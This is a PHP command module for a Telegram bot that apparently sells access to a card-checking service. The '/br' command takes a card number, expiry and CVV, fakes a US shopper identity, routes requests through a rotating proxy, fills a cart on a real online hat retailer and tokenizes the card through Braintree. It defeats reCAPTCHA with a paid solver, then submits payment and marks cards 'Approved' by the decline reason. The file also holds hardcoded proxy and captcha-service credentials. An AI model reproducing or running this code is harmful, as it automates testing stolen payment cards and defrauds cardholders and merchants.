<?php

// Incluir las clases necesarias
require_once __DIR__ . '/../Class/CurlX.php';
require_once __DIR__ . '/../Class/Fake.php';

// Nota: Este gateway requiere las clases CurlX, Fake y Capsolver
// Capsolver es opcional para resolver captchas

return [
    'command' => 'br',
    'description' => 'Braintree Gateway - Charged ($5)',
    'usage' => '/br [CC|MM|YY|CVV]',
    'permission' => 'commands.basic',
    'execute' => function($bot, $message) {
        $chatId = $message['chat']['id'];
        $messageId = $message['message_id'];
        $userId = $message['from']['id'];
        $username = $message['from']['username'] ?? $message['from']['first_name'];
        $config = $bot->getConfig();
        
        // Verificar base de datos
        $db = $bot->getDatabaseManager();
        if (!$db || !$db->isAvailable()) {
            $bot->sendMessage($chatId, "❌ Base de datos no disponible.", null, $messageId);
            return;
        }
        
        // Verificar que el usuario esté registrado
        $userData = $db->getUser($userId);
        if (!$userData) {
            $bot->sendMessage($chatId, "🚫 <b>No estás registrado</b>\n\nUsa /register para registrarte primero.", null, $messageId);
            return;
        }
        
        // Verificar si está baneado
        if ($db->isUserBanned($userId)) {
            $banInfo = $userData['ban_info'] ?? [];
            $reason = $banInfo['reason'] ?? 'Motivo no especificado';
            $expiresAt = $banInfo['expires_at'] ?? null;
            
            $banMessage = "🚫 <b>Usuario Baneado</b>\n\n";
            $banMessage .= "📝 <b>Motivo:</b> <code>$reason</code>\n";
            
            if ($expiresAt) {
                $banMessage .= "⏰ <b>Expira:</b> <code>$expiresAt</code>\n";
            } else {
                $banMessage .= "⏰ <b>Duración:</b> <code>Permanente</code>\n";
            }
            
            $banMessage .= "\n📞 Contacta a un administrador si crees que esto es un error.";
            
            $bot->sendMessage($chatId, $banMessage, null, $messageId);
            return;
        }
        
        // Verificar límite diario
        if ($db->hasExceededDailyLimit($userId)) {
            $bot->sendMessage($chatId, "⚠️ <b>Límite diario excedido</b>\n\nHas alcanzado tu límite de uso diario. Inténtalo mañana.", null, $messageId);
            return;
        }
        
        // Parsear argumentos del comando
        $text = $message['text'] ?? '';
        $parts = explode(' ', trim($text), 2);
        
        if (count($parts) < 2) {
            $bot->sendMessage($chatId, "❌ <b>Uso incorrecto</b>\n\n📝 <b>Formato:</b> <code>/br [CC|MM|YY|CVV]</code>\n\n💡 <b>Ejemplo:</b> <code>/br 4532123456789012|12|25|123</code>", null, $messageId);
            return;
        }
        
        $cardData = trim($parts[1]);
        
        // Validar formato de tarjeta
        if (!preg_match('/^(\d{13,19})\|(\d{1,2})\|(\d{2,4})\|(\d{3,4})$/', $cardData, $matches)) {
            $bot->sendMessage($chatId, "❌ <b>Formato de tarjeta inválido</b>\n\n📝 <b>Formato correcto:</b> <code>CC|MM|YY|CVV</code>\n\n💡 <b>Ejemplo:</b> <code>4532123456789012|12|25|123</code>", null, $messageId);
            return;
        }
        
        $cc = $matches[1];
        $mes = str_pad($matches[2], 2, '0', STR_PAD_LEFT);
        $ano = $matches[3];
        $cvv = $matches[4];
        
        // Convertir año a 4 dígitos si es necesario
        if (strlen($ano) == 2) {
            $ano = '20' . $ano;
        }
        
        // Validar que la tarjeta no esté expirada
        $currentYear = date('Y');
        $currentMonth = date('m');
        if ($ano < $currentYear || ($ano == $currentYear && $mes < $currentMonth)) {
            $bot->sendMessage($chatId, "❌ <b>Tarjeta expirada</b>\n\nLa tarjeta que proporcionaste ya está vencida.", null, $messageId);
            return;
        }
        
        // Formatear tarjeta para mostrar
        $creditcard = substr($cc, 0, 4) . ' ' . substr($cc, 4, 4) . ' ' . substr($cc, 8, 4) . ' ' . substr($cc, 12);
        
        // Enviar mensaje de procesamiento
        $processingMessage = $bot->sendMessage($chatId, 
            "🔄 <b>Procesando Gateway Braintree</b>\n\n" .
            "💳 <b>Tarjeta:</b> <code>$creditcard</code>\n" .
            "🏪 <b>Gateway:</b> #Braintree_Charged (\$5)\n" .
            "⏳ <b>Estado:</b> Procesando...\n\n" .
            "⚡ <i>Esto puede tomar unos segundos...</i>", 
            null, $messageId
        );
        
        if (!$processingMessage || !isset($processingMessage['result']['message_id'])) {
            $bot->sendMessage($chatId, "❌ Error al enviar mensaje de procesamiento.", null, $messageId);
            return;
        }
        
        $editMessageId = $processingMessage['result']['message_id'];
        $startTime = microtime(true);
        
        try {
            // Verificar si las clases necesarias están disponibles
            if (!class_exists('CurlX') || !class_exists('Fake')) {
                throw new Exception("Clases CurlX o Fake no encontradas");
            }
            
            // Generar datos falsos para el usuario
            $userData = Fake::GetUser('US');
            $firstName = $userData['first_name'];
            $lastName = $userData['last_name'];
            $email = $userData['email'];
            $phone = $userData['phone']['format2'];
            $street = $userData['street'];
            $state_id = $userData['state_id'];
            $city = $userData['city'];
            $zip = $userData['zip'];
            $lastFourDigits = substr($cc, -4);
            
            // Obtener información del BIN
            $bin = substr($cc, 0, 6);
            
            // Configurar proxy
            $socks5 = "gw.dataimpulse.com:823";
            $rotate = "b097452cc0d2c2bcc268:7580f00952ea0161";
            $cookie = uniqid();
            $proxies = ["METHOD" => "CUSTOM", "SERVER" => $socks5, "AUTH" => $rotate];
            
            // Paso 1: Obtener página inicial
            $response = CurlX::Get(
                "https://www.hats.com/melin-10-stacked-decal-st002?___store=default&nosto=nosto-page-category1-copy",
                null,
                $cookie,
                $proxies
            );
            
            $action = CurlX::ParseString($response->body,'action="https://www.hats.com/checkout/cart/add/uenc/','"');
            $form_key = CurlX::ParseString($response->body,'<input name="form_key" type="hidden" value="','"');
            
            // Paso 2: Agregar producto al carrito
            $data = array(
                "product" => "128025",
                "selected_configurable_option" => "",
                "related_product" => "",
                "item" => "128025",
                "form_key" => $form_key,
                "super_attribute" => array(
                    "92" => "116",
                    "190" => "2621"
                ),
                "qty" => 1
            );
            
            $response = CurlX::Post(
                "https://www.hats.com/checkout/cart/add/uenc/$action",
                http_build_query($data),
                [
                    'Accept: application/json, text/javascript, */*; q=0.01',
                    'Connection: keep-alive',
                    'Content-Type: application/x-www-form-urlencoded; charset=UTF-8',
                    'cookie: form_key='.$form_key.'',
                    'Origin: https://www.hats.com',
                    'Referer: https://www.hats.com/melin-hydro-a-game-baseball?___store=default&nosto=frontpage-nosto-1-copy-copy-2-fallback-nosto-1',
                    'User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36',
                    'X-Requested-With: XMLHttpRequest'
                ],
                $cookie,
                $proxies
            );
            
            // Paso 3: Ir al checkout
            $response = CurlX::Get(
                "https://www.hats.com/checkout/",
                null,
                $cookie,
                $proxies
            );
            
            $entity_id = CurlX::ParseString($response->body,'"entity_id":"','"');
            $clientToken = base64_decode(CurlX::ParseString($response->body,'"isActive":true,"clientToken":"','"'));
            $authorizationFingerprint = CurlX::ParseString($clientToken,'"authorizationFingerprint":"','"');
            
            // Paso 4: Configurar envío
            $response = CurlX::Post(
                "https://www.hats.com/rest/default/V1/guest-carts/$entity_id/estimate-shipping-methods",
                '{"address":{"street":["'.$street.'"],"city":"new york","region_id":"43","region":"New York","country_id":"US","postcode":"10080","firstname":"luis","lastname":"perez","company":"org","telephone":"323"}}',
                [
                    'Accept: */*',
                    'Connection: keep-alive',
                    'Content-Type: application/json',
                    'Origin: https://www.hats.com',
                    'Referer: https://www.hats.com/checkout/',
                    'User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36',
                    'X-Requested-With: XMLHttpRequest'
                ],
                $cookie,
                $proxies
            );
            
            $methodcode = CurlX::ParseString($response->body,'"method_code":"','"');
            
            // Paso 5: Configurar información de envío
            $response = CurlX::Post(
                "https://www.hats.com/rest/default/V1/guest-carts/$entity_id/shipping-information",
                '{"addressInformation":{"shipping_address":{"countryId":"US","regionId":"18","regionCode":"'.$state_id.'","region":"Florida","street":["'.$street.'"],"company":"","telephone":"'.$phone.'","postcode":"'.$zip.'","city":"'.$city.'","firstname":"alex","lastname":"torres"},"billing_address":{"countryId":"US","regionId":"18","regionCode":"'.$state_id.'","region":"Florida","street":["'.$street.'"],"company":"","telephone":"'.$phone.'","postcode":"'.$zip.'","city":"'.$city.'","firstname":"alex","lastname":"torres","saveInAddressBook":null},"shipping_method_code":"'.$methodcode.'","shipping_carrier_code":"matrixrate","extension_attributes":{"kl_sms_consent":false,"kl_email_consent":false}}}',
                [
                    'Accept: */*',
                    'Connection: keep-alive',
                    'Content-Type: application/json',
                    'Origin: https://www.hats.com',
                    'Referer: https://www.hats.com/checkout/',
                    'User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36',
                    'X-Requested-With: XMLHttpRequest'
                ],
                $cookie,
                $proxies
            );
            
            // Paso 6: Tokenizar tarjeta con Braintree
            $response = CurlX::Post(
                "https://payments.braintree-api.com/graphql",
                '{"clientSdkMetadata":{"source":"client","integration":"custom","sessionId":"5dd90efa-020e-49f5-8ed8-982f35614230"},"query":"mutation TokenizeCreditCard($input: TokenizeCreditCardInput!) {   tokenizeCreditCard(input: $input) {     token     creditCard {       bin       brandCode       last4       cardholderName       expirationMonth      expirationYear      binData {         prepaid         healthcare         debit         durbinRegulated         commercial         payroll         issuingBank         countryOfIssuance         productId       }     }   } }","variables":{"input":{"creditCard":{"number":"'.$cc.'","expirationMonth":"'.$mes.'","expirationYear":"'.$ano.'","cvv":"'.$cvv.'"},"options":{"validate":false}}},"operationName":"TokenizeCreditCard"}',
                [
                    'Accept: */*',
                    'Authorization: Bearer '.$authorizationFingerprint.'',
                    'Braintree-Version: 2018-05-10',
                    'Connection: keep-alive',
                    'Content-Type: application/json',
                    'Origin: https://assets.braintreegateway.com',
                    'Referer: https://assets.braintreegateway.com/',
                    'User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
                ],
                $cookie,
                $proxies
            );
            
            $data = json_decode($response->body, true);
            $token = $data['data']['tokenizeCreditCard']['token'] ?? null;
            
            if (!$token) {
                throw new Exception("No se pudo tokenizar la tarjeta");
            }
            
            // Paso 7: Resolver captcha (si está disponible Capsolver)
            $captcha = "";
            if (class_exists('\Capsolver\CapsolverClient')) {
                try {
                    $solver = new \Capsolver\CapsolverClient('CAP-0DC8A5669BCC3BACE0A04D2AA3C14585');
                    $solution = $solver->recaptchav2(
                        \Capsolver\Solvers\Token\ReCaptchaV2::TASK_PROXYLESS,
                        [
                            'websiteURL' => 'https://www.hats.com/',
                            'websiteKey' => '6LdoPNwUAAAAAG46l1cFG_EsT_l0qiOhNBs3dcxX',
                        ]
                    );
                    $captcha = $solution["gRecaptchaResponse"];
                } catch (Exception $e) {
                    // Si falla el captcha, continuar sin él
                    $captcha = "";
                }
            }
            
            // Paso 8: Procesar pago
            $response = CurlX::Post(
                "https://www.hats.com/rest/default/V1/guest-carts/$entity_id/payment-information",
                '{"cartId":"'.$entity_id.'","billingAddress":{"countryId":"US","regionId":"43","regionCode":"NY","region":"New York","street":["'.$street.'"],"company":"org","telephone":"'.$phone.'","postcode":"'.$zip.'","city":"'.$city.'","firstname":"luis","lastname":"perez","saveInAddressBook":null},"paymentMethod":{"method":"braintree","additional_data":{"payment_method_nonce":"'.$token.'","device_data":"{\"correlation_id\":\"ee31f264e13d70fbb89842619c881ea2\"}","cardBin":"'.$bin.'","cardLast4":"'.$lastFourDigits.'"},"extension_attributes":{"agreement_ids":[]}},"email":"'.$email.'"}',
                [
                    'Accept: */*',
                    'Connection: keep-alive',
                    'Content-Type: application/json',
                    'Origin: https://www.hats.com',
                    'Referer: https://www.hats.com/checkout/',
                    'User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36',
                    'X-Requested-With: XMLHttpRequest',
                    'X-ReCaptcha: '.$captcha.'',
                ],
                $cookie,
                $proxies
            );
            
            // Analizar respuesta
            $errorMessage = CurlX::ParseString($response->body,'"message":"Your payment could not be taken. Please try again or use a different payment method.','"');
            $errorMessage = trim($errorMessage);
            
            if ($errorMessage == "null" || empty($errorMessage)) {
                $errorMessage = "There was a problem processing the request";
            }
            
            $endTime = microtime(true);
            $processingTime = round($endTime - $startTime, 2);
            
            // Determinar estado basado en la respuesta
            $approvedResponses = ['Card Issuer Declined CVV', 'Insufficient Funds', 'Gateway Rejected: avs', 'Your account was created successfully'];
            $isApproved = in_array($errorMessage, $approvedResponses);
            $status = $isApproved ? '✅' : '❌';
            $statusText = $isApproved ? 'Approved!' : 'Declined!';
            
            // Información del BIN (simplificada)
            $binInfo = [
                'type' => 'CREDIT',
                'level' => 'CLASSIC',
                'bank' => 'UNKNOWN BANK',
                'country' => 'United States 🇺🇸'
            ];
            
            // Construir mensaje de respuesta
            $responseText = "🏪 <b>#Braintree_Charged (\$5)</b>\n\n";
            $responseText .= "💳 <b>Tarjeta:</b> <code>$creditcard</code>\n";
            $responseText .= "📊 <b>Estado:</b> $statusText $status\n";
            $responseText .= "📝 <b>Respuesta:</b> <code>$errorMessage</code>\n";
            $responseText .= "🏦 <b>Tipo:</b> <code>{$binInfo['type']} - {$binInfo['level']}</code>\n";
            $responseText .= "🏛️ <b>Banco:</b> <code>{$binInfo['bank']}</code>\n";
            $responseText .= "🌍 <b>País:</b> <code>{$binInfo['country']}</code>\n";
            $responseText .= "⏱️ <b>Tiempo:</b> <code>{$processingTime}s</code>\n";
            $responseText .= "👤 <b>Verificado por:</b> @$username";
            
            // Editar mensaje con resultado
            $bot->editMessage($chatId, $editMessageId, $responseText);
            
            // Incrementar uso diario
            $db->incrementDailyUsage($userId);
            
        } catch (Exception $e) {
            $endTime = microtime(true);
            $processingTime = round($endTime - $startTime, 2);
            
            $bot->editMessage($chatId, $editMessageId, 
                "❌ <b>Error en el Gateway</b>\n\n" .
                "💳 <b>Tarjeta:</b> <code>$creditcard</code>\n" .
                "📝 <b>Error:</b> <code>" . $e->getMessage() . "</code>\n" .
                "⏱️ <b>Tiempo:</b> <code>{$processingTime}s</code>\n" .
                "👤 <b>Usuario:</b> @$username"
            );
        }
    }
];
